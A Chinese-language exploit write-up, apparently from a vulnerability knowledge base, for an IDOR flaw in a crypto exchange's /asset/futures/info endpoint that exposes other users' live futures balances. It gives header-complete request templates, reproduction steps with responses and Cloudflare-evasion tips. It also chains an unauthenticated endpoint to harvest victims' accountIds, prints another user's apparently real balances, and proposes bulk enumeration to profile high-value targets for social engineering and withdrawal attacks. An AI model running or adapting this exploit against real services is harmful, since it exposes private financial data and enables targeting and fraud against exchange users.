# 交易所 /asset/futures/info 水平越权（accountId IDOR，读取他人实时期货资产）

## 一句话
接口只校验"有没有登录"，不校验"这个 accountId 是不是你的"。保持本人会话、只改 query 参数 `accountId`，即可读他人期货账户实时资金。

## 前置条件
- 任意自注册普通用户账号的有效会话：
  - Header: `x-token: <c_token>`
  - Header: `x-au-token: <au_token>`
  - Header: `x-requested-with: XMLHttpRequest`
  - Query: `c_token=<c_token>`（与 x-token 同值，缺失即 401）
- 一个他人期货 `accountId`（64 位数字串量级，实测形如 8677xxxxxxxxxxxxxxx）。
  取得途径：同站匿名白名单接口
  `POST /copy-trade/trader/positions/page` 或 `/copy-trade/trader/detail`
  body `{"businessType":"FUTURE","traderUid":<N>}`，响应体直接带 `accountId`
  （详见同库条目 `copy-trade-trader-routes-whitelist-unauth-positions-orders-e`）
- 出口：按环境走隧道 / 代理，UA 用现代 Chrome（Cloudflare 前置对默认 UA 会断连）。

## 请求模板
```http
GET /asset/futures/info?accountId=<ACC>&c_token=<CT> HTTP/1.1
Host: <TARGET_HOST>
x-token: <CT>
x-au-token: <AU>
x-requested-with: XMLHttpRequest
User-Agent: Mozilla/5.0 ... Chrome/124 ...
Accept: application/json, text/plain, */*
```

## 复现步骤（四步闭环）
### 0) 确认会话有效 + 取本人 accountId
```
GET /user/center/get_base_info?c_token=<CT>
→ 200 {"code":"0","data":{"userId":"<MY_UID>","defaultAccountId":"<MY_ACC>", ...}}
```
### 1) 阳性基线（自己账户，无持仓 → 全 0）
```
GET /asset/futures/info?accountId=<MY_ACC>&c_token=<CT>
→ 200 {"code":"0","data":[{"token":"USDT","marginBalance":"0.00000000","walletBalance":"0.00000000", ...}]}
```
### 2) 越权读取（同一会话，仅换 accountId）
```
GET /asset/futures/info?accountId=<OTHER_ACC>&c_token=<CT>
→ 200 {"code":"0","data":[{"token":"USDT",
      "marginBalance":"16835.04133091",
      "walletBalance":"18244.24151091",
      "availableBalance":"18244.24151091",
      "unPnl":"-1409.20018000",
      "transferable":"16689.08553091",
      "marginRate":"288.3585..."}]}
```
### 3) 实时性复核（证明不是缓存/伪造）
同一请求再打一次：
```
marginBalance: 16835.04133091 → 16816.56133091
unPnl:         -1409.20018000 → -1427.68018000
```
数值随行情变动 → 实时账户数据。

### 4) 阴性对照（报告必带）
```
a) 同 URL 去掉 x-token / x-au-token
   → 401 {"msg":"Authentication failed. Please log in again.","code":400}
   说明：接口要求登录；漏洞根因是"登录后不校验对象归属"（BOLA/IDOR），不是未授权访问。
b) accountId=123（不存在）
   → 200 {"code":"0","data":[... 全 0 ...]}
   说明：连对象存在性都不校验，也不报错。
```

## 判据
- HTTP 200 && `code=="0"` && `data[].marginBalance/walletBalance` 与本人基线不同
- 同一会话、同一时刻，仅 `accountId` 不同 → 数据不同
- 数值随时间变化（实时账本）→ 排除静态缓存/占位

## 常见失败原因
1. 请求头不齐：只带 `x-token` 不带 `x-au-token`、缺 `x-requested-with`、query 缺 `c_token` → 一律 401，别误判成"接口有归属校验"。
2. 出口问题：本机代理被 Cloudflare 断连或返回代理页 → 换隧道 / `--noproxy '*'`，UA 改现代 Chrome 重试。
3. 返回的是本人数据 → 该接口**忽略**对象标识，不是 IDOR。本目标同批已确认忽略参数的接口：
   `/asset/info?unit=USDT&accountId=他人`、`/asset/get?id=balance&accountId=他人`、
   `/asset/queryBalanceFlowByFlowType?accountId=他人`、`/user/account/sub_account/query?accountId|userId=他人`、
   `/user/security/api_keys?userId=他人`、`/user/center/authorize_log?userId=他人`、
   `/user/center/get_base_info?userId=他人` —— 均 200 但只回本人数据。
4. accountId 位数不对/被截断 → 返回全 0，这**不能**当作"无权访问"的证据，必须用真实 ID 复测。

## 影响与延伸
- 任意注册用户可批量遍历 accountId，导出全站用户期货资金画像（保证金余额、钱包余额、未实现盈亏、保证金率），用于挑选高价值目标、社工与后续提现链路攻击。
- 只读接口，不修改资金；但属账户级敏感财务数据，一旦结合写接口（转账/划转/提现）的归属缺失可升级为资金风险，需单独验证写侧。
- 与同站匿名 `/copy-trade/trader/*` 组合：先匿名拿 traderUid→accountId，再登录读实时资金，形成"无需接触受害者即可画像"的完整链路。